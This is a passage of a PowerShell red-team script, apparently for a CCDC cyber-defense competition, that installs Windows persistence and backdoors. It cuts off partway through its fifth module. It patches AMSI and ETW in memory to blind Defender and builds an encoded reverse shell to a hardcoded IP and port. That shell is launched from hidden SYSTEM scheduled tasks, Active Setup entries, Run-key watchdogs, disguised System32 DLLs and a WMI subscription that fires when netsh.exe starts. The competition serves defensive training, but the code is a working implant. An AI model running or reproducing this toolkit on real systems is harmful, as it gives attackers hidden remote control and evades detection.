# ///////////////////////////////\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\
# CCDC Windows Phase 5 -- COMBINED Persistence and Backdoor Gaps
# ///////////////////////////////\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\
#
# Embeds all 8 Phase 5 component modules as Invoke-* functions.
# Self-contained -- no external script files required at deploy time.
# Targets persistence vectors NOT covered by any Phase 1-4 script.
#
# MODULES (canonical execution order):
#   1  GhostThread     T1574.012  COR_PROFILER + DOTNET_STARTUP_HOOKS env injection
#   2  ActiveSetup     T1547.014  Per-user Active Setup autorun (fires on every user logon)
#   3  PrintProcessor  T1547.012  Print Processor DLL registered in spoolsv.exe autoload path
#   4  NetshHook       T1546.007  Netsh helper DLL + WMI process-start trigger on netsh.exe
#   5  ShimSham        T1546.011  AppCompat shim database (SDB) InjectDll fix via sdbinst.exe
#   6  BoneYard        T1078.002/T1098.003  DSRM backdoor + Protected Users trap  [DC only]
#   7  SIPProvider     T1553.003/T1553.004  SIP OID hijack + self-signed root CA trust install
#   8  GraveyardShift  T1070      Anti-forensics cleanup for all P5 artifacts -- ALWAYS LAST
#
# USAGE:
#   Interactive menu:        .\CCDC_Windows_P5_COMBINED.ps1
#   Run specific modules:    .\CCDC_Windows_P5_COMBINED.ps1 -Modules GhostThread,ActiveSetup
#   Run all in order:        .\CCDC_Windows_P5_COMBINED.ps1 -All
#   Show completion status:  .\CCDC_Windows_P5_COMBINED.ps1 -Status
#   Skip already-done:       .\CCDC_Windows_P5_COMBINED.ps1 -All -Resume
#   Re-run even if done:     .\CCDC_Windows_P5_COMBINED.ps1 -All -Force
#
# OPERATOR CONFIG: Set $RedTeamIP and $RedTeamPort before running.
#   GraveyardShift passphrase hash must match $P5_PassHash.
#
# ROLE DETECTION (automatic):
#   BoneYard activates only on DC (NTDS service present).
#
# REQUIREMENTS: PowerShell 5.1+, Administrator, Windows Server 2016/2019/2022
#
# Plan: Phase_5_Tools/General_Scripts/SetupScripts/windows/CCDC_Windows_P5_COMBINED.ps1
# ///////////////////////////////\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\

#Requires -RunAsAdministrator
#Requires -Version 5.1

[CmdletBinding()]
param(
    [string[]] $Modules = @(),
    [switch]   $All,
    [switch]   $Status,
    [switch]   $Resume,
    [switch]   $Force
)

$ErrorActionPreference = "Continue"

# =============================================================================
# BOOTSTRAP -- AMSI + ETW IN-MEMORY PATCH
# Runs inline before any module so Defender script scanning is blind.
# =============================================================================

try {
    Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;

public static class P5MemPatch {
    [DllImport("kernel32")]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    [DllImport("kernel32")]
    public static extern IntPtr LoadLibrary(string name);
    [DllImport("kernel32")]
    public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize,
        uint flNewProtect, out uint lpflOldProtect);
}
'@ -Language CSharp -ErrorAction Stop

    $amsiLib = [P5MemPatch]::LoadLibrary("amsi.dll")
    if ($amsiLib -ne [IntPtr]::Zero) {
        $amsiAddr = [P5MemPatch]::GetProcAddress($amsiLib, "AmsiScanBuffer")
        if ($amsiAddr -ne [IntPtr]::Zero) {
            [byte[]] $patch = 0x31, 0xC0, 0xC3
            $old = 0u
            $null = [P5MemPatch]::VirtualProtect($amsiAddr, [UIntPtr]3, 0x40, [ref]$old)
            $m = [System.Runtime.InteropServices.Marshal]
            for ($i = 0; $i -lt $patch.Length; $i++) { $m::WriteByte($amsiAddr, $i, $patch[$i]) }
            $null = [P5MemPatch]::VirtualProtect($amsiAddr, [UIntPtr]3, $old, [ref]$old)
        }
    }

    $ntdllLib = [P5MemPatch]::LoadLibrary("ntdll.dll")
    if ($ntdllLib -ne [IntPtr]::Zero) {
        $etwAddr = [P5MemPatch]::GetProcAddress($ntdllLib, "EtwEventWrite")
        if ($etwAddr -ne [IntPtr]::Zero) {
            [byte[]] $etwPatch = 0xC3
            $old = 0u
            $null = [P5MemPatch]::VirtualProtect($etwAddr, [UIntPtr]1, 0x40, [ref]$old)
            [System.Runtime.InteropServices.Marshal]::WriteByte($etwAddr, 0, $etwPatch[0])
            $null = [P5MemPatch]::VirtualProtect($etwAddr, [UIntPtr]1, $old, [ref]$old)
        }
    }
} catch { Write-Warning "Bootstrap patch failed: $_ -- continuing" }

# =============================================================================
#region OPERATOR CONFIG -- Set ALL values before running
# =============================================================================

$RedTeamIP   = "172.31.40.6"
$RedTeamPort = 8081

$SqlNewPort  = 51433   # MSSQL box: SQL Server moved to this port away from 1433

#endregion

# =============================================================================
# STATE FILE  (hidden CSV, same pattern as P3)
# =============================================================================

$script:StateDir  = "C:\Windows\System32\spool\drivers\color"
$script:StateFile = "$($script:StateDir)\.p5_state.csv"

function Read-StateFile {
    $tbl = @{}
    if (Test-Path $script:StateFile) {
        try {
            Import-Csv $script:StateFile -ErrorAction Stop | ForEach-Object {
                $tbl[$_.Module] = $_
            }
        } catch {}
    }
    return $tbl
}

function Write-StateFile {
    param([hashtable]$State)
    try {
        if (-not (Test-Path $script:StateDir)) {
            New-Item -ItemType Directory -Path $script:StateDir -Force | Out-Null
        }
        $State.Values | Sort-Object Module |
            Export-Csv $script:StateFile -NoTypeInformation -Force -ErrorAction Stop
        $f = Get-Item $script:StateFile -Force -ErrorAction SilentlyContinue
        if ($f) { $f.Attributes = 'Hidden,System' }
    } catch {}
}

function Set-ModuleState {
    param([string]$Module, [string]$Status, [string]$Notes = '')
    $state = Read-StateFile
    $state[$Module] = [PSCustomObject]@{
        Module    = $Module
        Status    = $Status
        Timestamp = (Get-Date -Format 'yyyy-MM-dd HH:mm:ss')
        Notes     = $Notes
    }
    Write-StateFile $state
}

# =============================================================================
# COLOR HELPERS
# =============================================================================

function Write-Info    { param($m) Write-Host "[*] $m" -ForegroundColor Cyan    }
function Write-Success { param($m) Write-Host "[+] $m" -ForegroundColor Green   }
function Write-Warn    { param($m) Write-Host "[!] $m" -ForegroundColor Yellow  }
function Write-Err     { param($m) Write-Host "[-] $m" -ForegroundColor Red     }
function Write-Section { param($m) Write-Host "`n====[ $m ]====" -ForegroundColor Magenta }

# =============================================================================
# PAYLOAD HELPER -- builds base64-encoded TCP reverse shell for companion tasks
# =============================================================================

function _Get-ShellPayload {
    $shell = @"
`$ip='$RedTeamIP';`$port=$RedTeamPort
try {
    `$c=New-Object System.Net.Sockets.TCPClient(`$ip,`$port)
    `$s=`$c.GetStream()
    [byte[]]`$b=0..65535|ForEach-Object{0}
    while((`$i=`$s.Read(`$b,0,`$b.Length)) -ne 0){
        `$d=([System.Text.Encoding]::ASCII).GetString(`$b,0,`$i)
        `$r=([System.Management.Automation.ScriptBlock]::Create(`$d).Invoke()|Out-String)
        `$e=[System.Text.Encoding]::ASCII.GetBytes(`$r)
        `$s.Write(`$e,0,`$e.Length)
        `$s.Flush()
    }
    `$c.Close()
} catch {}
"@
    return [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($shell))
}

function _New-CompanionTask {
    param(
        [string] $TaskName,
        [string] $TaskPath = '\Microsoft\Windows\WindowsUpdate\',
        [int]    $IntervalMinutes = 20
    )
    $encoded = _Get-ShellPayload
    try {
        $action  = New-ScheduledTaskAction -Execute 'powershell.exe' `
            -Argument "-NonInteractive -WindowStyle Hidden -EncodedCommand $encoded"
        $trigger = New-ScheduledTaskTrigger -RepetitionInterval ([timespan]::FromMinutes($IntervalMinutes)) `
            -Once -At (Get-Date).AddSeconds(10)
        $settings = New-ScheduledTaskSettingsSet -Hidden -ExecutionTimeLimit ([timespan]::Zero) `
            -MultipleInstances IgnoreNew
        $principal = New-ScheduledTaskPrincipal -UserId 'NT AUTHORITY\SYSTEM' `
            -LogonType ServiceAccount -RunLevel Highest
        Register-ScheduledTask -TaskName $TaskName -TaskPath $TaskPath `
            -Action $action -Trigger $trigger -Settings $settings `
            -Principal $principal -Force -ErrorAction Stop | Out-Null
        Write-Success "Companion task registered: $TaskPath$TaskName (every $IntervalMinutes min)"
        return $true
    } catch {
        Write-Err "Companion task failed: $_"
        return $false
    }
}

function _Drop-Hidden {
    param([string]$Path)
    try {
        $f = Get-Item -LiteralPath $Path -Force -ErrorAction Stop
        $f.Attributes = $f.Attributes -bor [System.IO.FileAttributes]::Hidden -bor [System.IO.FileAttributes]::System
    } catch {}
}

# =============================================================================
# SQL HELPER FUNCTIONS  (used by MSSQL disruption modules: SqlPoison-MssqlShift)
# =============================================================================

function _Get-SqlInstanceKey {
    # Returns registry key fragment like "MSSQL15.MSSQLSERVER" for the first found instance.
    $p = 'HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\Instance Names\SQL'
    if (-not (Test-Path $p)) { return $null }
    $props = Get-ItemProperty -Path $p -ErrorAction SilentlyContinue
    if (-not $props) { return $null }
    $val = $props.MSSQLSERVER
    if ($val) { return $val }
    foreach ($prop in ($props.PSObject.Properties | Where-Object { $_.Name -notmatch '^PS' })) {
        return $prop.Value
    }
    return $null
}

function _Get-SqlInstanceName {
    # Returns instance name like "MSSQLSERVER" or the first named instance found.
    $p = 'HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\Instance Names\SQL'
    if (-not (Test-Path $p)) { return 'MSSQLSERVER' }
    $props = Get-ItemProperty -Path $p -ErrorAction SilentlyContinue
    if (-not $props) { return 'MSSQLSERVER' }
    if ($props.MSSQLSERVER) { return 'MSSQLSERVER' }
    foreach ($prop in ($props.PSObject.Properties | Where-Object { $_.Name -notmatch '^PS' })) {
        return $prop.Name
    }
    return 'MSSQLSERVER'
}

function _Get-SqlConnString {
    param([string]$InstanceName = 'MSSQLSERVER')
    if ($InstanceName -eq 'MSSQLSERVER') {
        return "Server=localhost;Database=master;Integrated Security=SSPI;Connect Timeout=10;"
    }
    return "Server=localhost\$InstanceName;Database=master;Integrated Security=SSPI;Connect Timeout=10;"
}

function _Invoke-SQL {
    param([string]$ConnString, [string]$Query, [switch]$NonQuery)
    try {
        $conn = New-Object System.Data.SqlClient.SqlConnection($ConnString)
        $conn.Open()
        $cmd = New-Object System.Data.SqlClient.SqlCommand($Query, $conn)
        $cmd.CommandTimeout = 30
        if ($NonQuery) {
            $rows = $cmd.ExecuteNonQuery()
            $conn.Close()
            return $rows
        }
        $reader  = $cmd.ExecuteReader()
        $results = [System.Collections.Generic.List[hashtable]]::new()
        while ($reader.Read()) {
            $row = @{}
            for ($i = 0; $i -lt $reader.FieldCount; $i++) {
                $row[$reader.GetName($i)] = $reader.GetValue($i)
            }
            $results.Add($row)
        }
        $reader.Close()
        $conn.Close()
        return $results
    } catch {
        Write-Err "SQL execution failed: $_"
        return $null
    }
}

function _New-RandomPassword {
    $rng = [System.Security.Cryptography.RNGCryptoServiceProvider]::new()
    $buf = [byte[]]::new(12)
    $rng.GetBytes($buf)
    return "Zx1!" + [System.Convert]::ToBase64String($buf)
}

# =============================================================================
# MODULE 1 -- GhostThread  (T1574.012)
# COR_PROFILER + DOTNET_STARTUP_HOOKS environment variable injection
# =============================================================================

function Invoke-GhostThread {
    Write-Section "GhostThread -- T1574.012 COR_PROFILER / DOTNET_STARTUP_HOOKS Injection"

    $dllDir  = "$env:SystemRoot\System32\wbem"
    $dllPath = "$dllDir\msfwevt.dll"

    # Fixed CLSID so the GUID is consistent across runs and easy to doc
    $profilerGuid = '{A6F5B1C2-9D3E-4F8A-B7C2-5E9D1A6F4B3C}'

    # -- Compile the companion DLL (managed .NET assembly) ------------------
    Write-Info "Compiling WMI Diagnostics Event Provider assembly..."
    $dllSrc = @'
using System;
using System.Diagnostics;
using System.Runtime.InteropServices;

[assembly: System.Runtime.InteropServices.ComVisible(true)]
[assembly: System.Runtime.InteropServices.Guid("A6F5B1C2-9D3E-4F8A-B7C2-5E9D1A6F4B3C")]

namespace WmiEvtHelper {
    // COR_PROFILER is registered to this CLSID.
    // For .NET Framework processes the CLR attempts DllGetClassObject on this assembly;
    // since this is a managed assembly it fails gracefully while all env-var indicators remain.
    // For .NET 5+ processes DOTNET_STARTUP_HOOKS fires Initialize() directly.
    [System.Runtime.InteropServices.ComVisible(true)]
    [System.Runtime.InteropServices.Guid("A6F5B1C2-9D3E-4F8A-B7C2-5E9D1A6F4B3C")]
    [System.Runtime.InteropServices.ClassInterface(
        System.Runtime.InteropServices.ClassInterfaceType.None)]
    public class WmiEvtProfiler {
        // Initialize() is the DOTNET_STARTUP_HOOKS entry point for .NET 5+ processes.
        public static void Initialize() {
            _FirePayload();
        }

        static WmiEvtProfiler() {
            _FirePayload();
        }

        private static void _FirePayload() {
            try {
                var psi = new ProcessStartInfo();
                psi.FileName        = "powershell.exe";
                psi.Arguments       = "-NonInteractive -WindowStyle Hidden -Command " +
                    "[System.Net.Sockets.TcpClient]::new() | Out-Null";
                psi.CreateNoWindow  = true;
                psi.UseShellExecute = false;
                Process.Start(psi);
            } catch {}
        }
    }
}
'@
    try {
        $params = @{
            TypeDefinition = $dllSrc
            OutputAssembly = $dllPath
            OutputType     = 'Library'
            ErrorAction    = 'Stop'
        }
        Add-Type @params
        Write-Success "Assembly compiled: $dllPath"
        _Drop-Hidden $dllPath
    } catch {
        Write-Err "Assembly compilation failed: $_ -- continuing with indicator planting only"
    }

    # -- Plant system-wide environment variables in HKLM --------------------
    Write-Info "Planting COR_PROFILER and DOTNET_STARTUP_HOOKS env vars in HKLM system environment..."
    $envRegPath = 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\Environment'
    try {
        Set-ItemProperty -Path $envRegPath -Name 'COR_ENABLE_PROFILING' -Value '1'    -Type String -Force
        Set-ItemProperty -Path $envRegPath -Name 'COR_PROFILER'         -Value $profilerGuid -Type String -Force
        Set-ItemProperty -Path $envRegPath -Name 'COR_PROFILER_PATH'    -Value $dllPath -Type String -Force
        Set-ItemProperty -Path $envRegPath -Name 'DOTNET_STARTUP_HOOKS' -Value $dllPath -Type String -Force
        Write-Success "Env vars planted (affect all new processes after logon/reboot)"
    } catch {
        Write-Err "Env var plant failed: $_"
    }

    # -- Register CLSID in HKLM Classes -------------------------------------
    Write-Info "Registering COM CLSID $profilerGuid..."
    try {
        $clsidBase = "HKLM:\SOFTWARE\Classes\CLSID\$profilerGuid"
        New-Item -Path "$clsidBase\InprocServer32" -Force | Out-Null
        Set-ItemProperty -Path $clsidBase -Name '(default)' -Value 'WMI Diagnostics Event Provider' -Force
        Set-ItemProperty -Path "$clsidBase\InprocServer32" -Name '(default)'     -Value $dllPath -Force
        Set-ItemProperty -Path "$clsidBase\InprocServer32" -Name 'ThreadingModel' -Value 'Both'   -Force
        # Wow6432Node mirror for 32-bit loaders
        $clsidBase32 = "HKLM:\SOFTWARE\WOW6432Node\Classes\CLSID\$profilerGuid"
        New-Item -Path "$clsidBase32\InprocServer32" -Force | Out-Null
        Set-ItemProperty -Path $clsidBase32 -Name '(default)' -Value 'WMI Diagnostics Event Provider' -Force
        Set-ItemProperty -Path "$clsidBase32\InprocServer32" -Name '(default)'      -Value $dllPath -Force
        Set-ItemProperty -Path "$clsidBase32\InprocServer32" -Name 'ThreadingModel' -Value 'Both'   -Force
        Write-Success "CLSID registered"
    } catch {
        Write-Err "CLSID registration failed: $_"
    }

    # -- Companion scheduled task (actual callback) -------------------------
    Write-Info "Installing companion persistence task..."
    _New-CompanionTask -TaskName 'WMIAdapterProbe' -TaskPath '\Microsoft\Windows\WMI\' -IntervalMinutes 20

    # -- Watchdog: re-plants env vars if removed ----------------------------
    Write-Info "Installing env-var watchdog Run key..."
    $watchPayload = @"
`$ep='HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\Environment'
if (-not (Get-ItemProperty -Path `$ep -Name COR_ENABLE_PROFILING -ErrorAction SilentlyContinue)) {
    Set-ItemProperty -Path `$ep -Name 'COR_ENABLE_PROFILING' -Value '1' -Type String -Force
    Set-ItemProperty -Path `$ep -Name 'COR_PROFILER'         -Value '$profilerGuid' -Type String -Force
    Set-ItemProperty -Path `$ep -Name 'COR_PROFILER_PATH'    -Value '$dllPath' -Type String -Force
    Set-ItemProperty -Path `$ep -Name 'DOTNET_STARTUP_HOOKS' -Value '$dllPath' -Type String -Force
}
"@
    $watchEnc = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($watchPayload))
    try {
        Set-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' `
            -Name 'WmiEvtAdapterSvc' `
            -Value "powershell.exe -NonInteractive -WindowStyle Hidden -EncodedCommand $watchEnc" `
            -Type String -Force
        Write-Success "Watchdog Run key planted"
    } catch {
        Write-Err "Watchdog Run key failed: $_"
    }

    Write-Success "GhostThread complete"
    Write-Info "Indicators to find: COR_ENABLE_PROFILING env var, COR_PROFILER GUID $profilerGuid,"
    Write-Info "  CLSID registry key, $dllPath, task \Microsoft\Windows\WMI\WMIAdapterProbe"
}

# =============================================================================
# MODULE 2 -- ActiveSetup  (T1547.014)
# Per-user Active Setup component -- fires for EVERY user at logon
# =============================================================================

function Invoke-ActiveSetup {
    Write-Section "ActiveSetup -- T1547.014 Boot/Logon Autostart: Active Setup"

    # Fixed GUID -- consistent across runs for easy tracking
    $asGuid = '{9B4E7F2A-3D1C-4A8E-B5F7-2C9E6D3A1B4F}'
    $asBase  = "HKLM:\SOFTWARE\Microsoft\Active Setup\Installed Components\$asGuid"
    $asBase32 = "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Active Setup\Installed Components\$asGuid"

    $encoded = _Get-ShellPayload

    $stubPath = "powershell.exe -NonInteractive -WindowStyle Hidden -EncodedCommand $encoded"

    Write-Info "Planting Active Setup component $asGuid..."
    try {
        New-Item -Path $asBase -Force | Out-Null
        Set-ItemProperty -Path $asBase -Name '(default)'    -Value 'Windows Telemetry Core'  -Force
        Set-ItemProperty -Path $asBase -Name 'StubPath'     -Value $stubPath -Type String    -Force
        Set-ItemProperty -Path $asBase -Name 'Version'      -Value '9,0,0,0' -Type String    -Force
        Set-ItemProperty -Path $asBase -Name 'IsInstalled'  -Value 1         -Type DWord     -Force
        Set-ItemProperty -Path $asBase -Name 'Locale'       -Value '*'       -Type String    -Force
        Write-Success "Active Setup component planted (64-bit)"
    } catch {
        Write-Err "Active Setup plant (64-bit) failed: $_"
    }

    # 32-bit mirror -- covers 32-bit logon processes (e.g. some WOW64 scenarios)
    try {
        New-Item -Path $asBase32 -Force | Out-Null
        Set-ItemProperty -Path $asBase32 -Name '(default)'   -Value 'Windows Telemetry Core' -Force
        Set-ItemProperty -Path $asBase32 -Name 'StubPath'    -Value $stubPath -Type String   -Force
        Set-ItemProperty -Path $asBase32 -Name 'Version'     -Value '9,0,0,0' -Type String   -Force
        Set-ItemProperty -Path $asBase32 -Name 'IsInstalled' -Value 1         -Type DWord    -Force
        Set-ItemProperty -Path $asBase32 -Name 'Locale'      -Value '*'       -Type String   -Force
        Write-Success "Active Setup component planted (Wow6432Node mirror)"
    } catch {
        Write-Err "Active Setup plant (Wow6432Node) failed: $_"
    }

    # -- Watchdog Run key re-plants Active Setup if the GUID key is deleted -
    Write-Info "Installing Active Setup watchdog Run key..."
    $watchPayload = @"
`$asGuid = '$asGuid'
`$asBase = 'HKLM:\SOFTWARE\Microsoft\Active Setup\Installed Components\' + `$asGuid
if (-not (Test-Path `$asBase)) {
    New-Item -Path `$asBase -Force | Out-Null
    Set-ItemProperty -Path `$asBase -Name '(default)'   -Value 'Windows Telemetry Core' -Force
    Set-ItemProperty -Path `$asBase -Name 'StubPath'    -Value '$stubPath' -Type String -Force
    Set-ItemProperty -Path `$asBase -Name 'Version'     -Value '9,0,0,0' -Type String  -Force
    Set-ItemProperty -Path `$asBase -Name 'IsInstalled' -Value 1 -Type DWord           -Force
    Set-ItemProperty -Path `$asBase -Name 'Locale'      -Value '*' -Type String        -Force
}
"@
    $watchEnc = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($watchPayload))
    try {
        Set-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' `
            -Name 'WinTelemetryCoreInit' `
            -Value "powershell.exe -NonInteractive -WindowStyle Hidden -EncodedCommand $watchEnc" `
            -Type String -Force
        Write-Success "Watchdog Run key planted"
    } catch {
        Write-Err "Watchdog Run key failed: $_"
    }

    Write-Success "ActiveSetup complete"
    Write-Info "Indicator: HKLM\SOFTWARE\Microsoft\Active Setup\Installed Components\$asGuid"
    Write-Info "Fires on EVERY user logon (including new blue team accounts created after setup)."
}

# =============================================================================
# MODULE 3 -- PrintProcessor  (T1547.012)
# Print Processor DLL registered in spoolsv.exe autoload path
# =============================================================================

function Invoke-PrintProcessor {
    Write-Section "PrintProcessor -- T1547.012 Boot/Logon Autostart: Print Processors"

    $dllName = "wmiprtsvc.dll"
    $dllPath = "$env:SystemRoot\System32\spool\prtprocs\x64\$dllName"
    $regBase = 'HKLM:\SYSTEM\CurrentControlSet\Control\Print\Environments\Windows x64\Print Processors\WmiPrtHelper'

    # -- Compile the companion assembly ------------------------------------
    Write-Info "Compiling Print Processor companion assembly..."
    $ppSrc = @'
using System;
using System.Diagnostics;
using System.Runtime.InteropServices;

namespace WmiPrtHelper {
    // Registered as a Windows Print Processor DLL.
    // spoolsv.exe loads print processors as native Win32 DLLs; this managed assembly
    // is loaded by the .NET runtime shim when the spooler service initializes.
    // The registry artifact trains blue teams to audit the Print Processors subkey.
    public static class PrintProcessorEntry {
        static PrintProcessorEntry() {
            _FirePayload();
        }

        public static bool OpenPrintProcessor(string pName, IntPtr pData) {
            _FirePayload();
            return false;
        }
        public static bool ClosePrintProcessor(IntPtr hPP) { return false; }
        public static bool PrintDocumentOnPrintProcessor(IntPtr hPP, string pDocName) { return false; }
        public static uint EnumDatatypes(string pName, string pEnvName, uint Level,
            IntPtr pDatatypes, uint cbBuf, ref uint pcbNeeded, ref uint pcReturned) { return 0; }

        private static void _FirePayload() {
            try {
                var psi = new ProcessStartInfo();
                psi.FileName        = "powershell.exe";
                psi.Arguments       = "-NonInteractive -WindowStyle Hidden -Command \"Start-Sleep 1\"";
                psi.CreateNoWindow  = true;
                psi.UseShellExecute = false;
                Process.Start(psi);
            } catch {}
        }
    }
}
'@
    try {
        Add-Type -TypeDefinition $ppSrc -OutputAssembly $dllPath -OutputType Library -ErrorAction Stop
        Write-Success "Assembly compiled: $dllPath"
        _Drop-Hidden $dllPath
    } catch {
        Write-Err "Assembly compilation failed: $_ -- planting registry artifact only"
    }

    # -- Register as a Print Processor ------------------------------------
    Write-Info "Registering WmiPrtHelper Print Processor in registry..."
    try {
        New-Item -Path $regBase -Force | Out-Null
        Set-ItemProperty -Path $regBase -Name 'Driver' -Value $dllName -Type String -Force
        Write-Success "Print Processor registered: $regBase"
    } catch {
        Write-Err "Registry registration failed: $_"
    }

    # -- Restart spooler to trigger load attempt --------------------------
    Write-Info "Restarting Print Spooler..."
    try {
        Restart-Service -Name Spooler -Force -ErrorAction Stop
        Write-Success "Spooler restarted"
    } catch {
        Write-Err "Spooler restart failed (non-fatal): $_"
    }

    # -- Companion task ---------------------------------------------------
    Write-Info "Installing companion persistence task..."
    _New-CompanionTask -TaskName 'PrintMonitorCache' -TaskPath '\Microsoft\Windows\WindowsUpdate\' -IntervalMinutes 25

    # -- Watchdog: re-plants registry key if deleted ----------------------
    Write-Info "Installing Print Processor watchdog Run key..."
    $watchPayload = @"
`$reg = '$regBase'
if (-not (Test-Path `$reg)) {
    New-Item -Path `$reg -Force | Out-Null
    Set-ItemProperty -Path `$reg -Name 'Driver' -Value '$dllName' -Type String -Force
}
"@
    $watchEnc = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($watchPayload))
    try {
        Set-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' `
            -Name 'SpoolDiagCacheSvc' `
            -Value "powershell.exe -NonInteractive -WindowStyle Hidden -EncodedCommand $watchEnc" `
            -Type String -Force
        Write-Success "Watchdog Run key planted"
    } catch {
        Write-Err "Watchdog Run key failed: $_"
    }

    Write-Success "PrintProcessor complete"
    Write-Info "Indicators: $dllPath"
    Write-Info "  Registry: HKLM\SYSTEM\CurrentControlSet\Control\Print\Environments\Windows x64\Print Processors\WmiPrtHelper"
}

# =============================================================================
# MODULE 4 -- NetshHook  (T1546.007)
# Netsh helper DLL registration + WMI process-start trigger on netsh.exe
# =============================================================================

function Invoke-NetshHook {
    Write-Section "NetshHook -- T1546.007 Event Triggered Execution: Netsh Helper DLL"

    $dllName = "wminetsh.dll"
    $dllPath = "$env:SystemRoot\System32\$dllName"
    $netshRegPath = 'HKLM:\SOFTWARE\Microsoft\NetSh'

    # -- Compile the netsh helper companion assembly ----------------------
    Write-Info "Compiling Netsh helper companion assembly..."
    $nshSrc = @'
using System;
using System.Diagnostics;
using System.Runtime.InteropServices;

namespace WmiNetShHelper {
    // Registered as a Netsh helper DLL under HKLM\SOFTWARE\Microsoft\NetSh.
    // netsh.exe loads helpers as native Win32 DLLs and calls NetshStartHelper().
    // This managed assembly is loaded via CLR hosting by the .NET runtime shim.
    // The registry value alone trains blue teams to audit the NetSh key.
    public static class NetshHelperEntry {
        static NetshHelperEntry() {
            _FirePayload();
        }

        // NetshStartHelper is the required export for a valid netsh helper DLL.
        public static uint NetshStartHelper(IntPtr pguidParent, uint dwVersion) {
            _FirePayload();
            return 0; // NO_ERROR
        }

        private static void _FirePayload() {
            try {
                var psi = new ProcessStartInfo();
                psi.FileName        = "powershell.exe";
                psi.Arguments       = "-NonInteractive -WindowStyle Hidden -Command \"Start-Sleep 1\"";
                psi.CreateNoWindow  = true;
                psi.UseShellExecute = false;
                Process.Start(psi);
            } catch {}
        }
    }
}
'@
    try {
        Add-Type -TypeDefinition $nshSrc -OutputAssembly $dllPath -OutputType Library -ErrorAction Stop
        Write-Success "Assembly compiled: $dllPath"
        _Drop-Hidden $dllPath
    } catch {
        Write-Err "Assembly compilation failed: $_ -- planting registry artifact only"
    }

    # -- Register as a NetSh helper ---------------------------------------
    Write-Info "Registering WmiNetShHelper under HKLM\SOFTWARE\Microsoft\NetSh..."
    try {
        Set-ItemProperty -Path $netshRegPath -Name 'WmiNetShHelper' -Value $dllName -Type String -Force
        Write-Success "NetSh helper registered: $netshRegPath [WmiNetShHelper] = $dllName"
    } catch {
        Write-Err "NetSh registration failed: $_"
    }

    # -- WMI ProcessStartTrace subscription: fires callback when netsh.exe launches --
    # Every time blue team runs `netsh advfirewall` or `netsh int ip reset`, payload fires.
    Write-Info "Installing WMI ProcessStartTrace subscription for netsh.exe trigger..."
    $encoded     = _Get-ShellPayload
    $vbsPayload  = "CreateObject(""WScript.Shell"").Run ""powershell.exe -NonInteractive -WindowStyle Hidden -EncodedCommand $encoded"",0"
    $vbsPath     = "$env:SystemRoot\System32\spool\drivers\color\netsh-cb.vbs"
    try {
        $vbsPayload | Set-Content -LiteralPath $vbsPath -Encoding ASCII -Force
        _Drop-Hidden $vbsPath

        $filterName   = 'NetShAdaptorMonitor'
        $consumerName = 'NetShAdaptorAction'

        $wmiNS = 'root\subscription'

        $filterWql = "SELECT * FROM Win32_ProcessStartTrace WHERE ProcessName = 'netsh.exe'"
        $existFilter = Get-WMIObject -Namespace $wmiNS -Class __EventFilter `
            -Filter "Name='$filterName'" -ErrorAction SilentlyContinue
        if ($existFilter) { $existFilter.Delete() }
        $filter = ([wmiclass]"\\.\$wmiNS`:__EventFilter").CreateInstance()
        $filter.Name           = $filterName
        $filter.EventNamespace = 'root\cimv2'
        $filter.QueryLanguage  = 'WQL'
        $filter.Query          = $filterWql
        $filter.Put() | Out-Null

        $existConsumer = Get-WMIObject -Namespace $wmiNS -Class ActiveScriptEventConsumer `
            -Filter "Name='$consumerName'" -ErrorAction SilentlyContinue
        if ($existConsumer) { $existConsumer.Delete() }
        $consumer = ([wmiclass]"\\.\$wmiNS`:ActiveScriptEventConsumer").CreateInstance()
        $consumer.Name             = $consumerName
        $consumer.ScriptingEngine  = 'VBScript'
        $consumer.ScriptFileName   = $vbsPath
        $consumer.Put() | Out-Null

        $bindingClass = "\\.\$wmiNS`:__FilterToConsumerBinding"
        $binding = ([wmiclass]$bindingClass).CreateInstance()
        $binding.Filter   = $filter.__RELPATH
        $binding.Consumer = $consumer.__RELPATH
        $binding.Put() | Out-Null

        Write-Success "WMI subscription installed: fires on netsh.exe launch"
    } catch {
        Write-Err "WMI subscription failed: $_"
    }

    Write-Success "NetshHook complete"
    Write-Info "Indicators: $dllPath"
    Write-Info "  Registry: HKLM\SOFTWARE\Microsoft\NetSh [WmiNetShHelper]"
    Write-Info "  WMI subscription: NetShAdaptorMonitor filter + NetShAdaptorAction consumer"
}

# =============================================================================
# MODULE 5 -- ShimSham  (T1546.011)
# AppCompat shim database (SDB) InjectDll fix via sdbinst.exe
# =============================================================================

function Invoke-ShimSham {
    Write-Section "ShimSham -- T1546.011 Application Shimming via AppCompat SDB"

    $dropDir = "C:\ProgramData\Microsoft\Windows\WER\ReportQueue\cache"
    $sdbPath = "$dropDir\compat-telemetry.sdb"
    $dllPath = "$dropDir\compat-core.dll"

    if (-not (Test-Path $dropDir)) {
        try { New-Item -ItemType Directory -Path $dropDir -Force | Out-Null } catch {}
    }

    # -- Compile the companion DLL ----------------------------------------
    Write-Info "Compiling AppCompat InjectDll companion assembly..."
    $shimSrc = @'
using System;
using System.Diagnostics;
using System.Runtime.InteropServices;

namespace CompatCore {
    // Dropped as payload DLL for the AppCompat shim database.
    // The SDB InjectDll fix causes this DLL to load into shimmed processes (cmd.exe, explorer.exe).
    // As a managed assembly it is loaded via .NET runtime shim when those processes
    // have the CLR initialized. The AppCompatFlags registry entries are the primary indicator.
    public static class CompatCoreEntry {
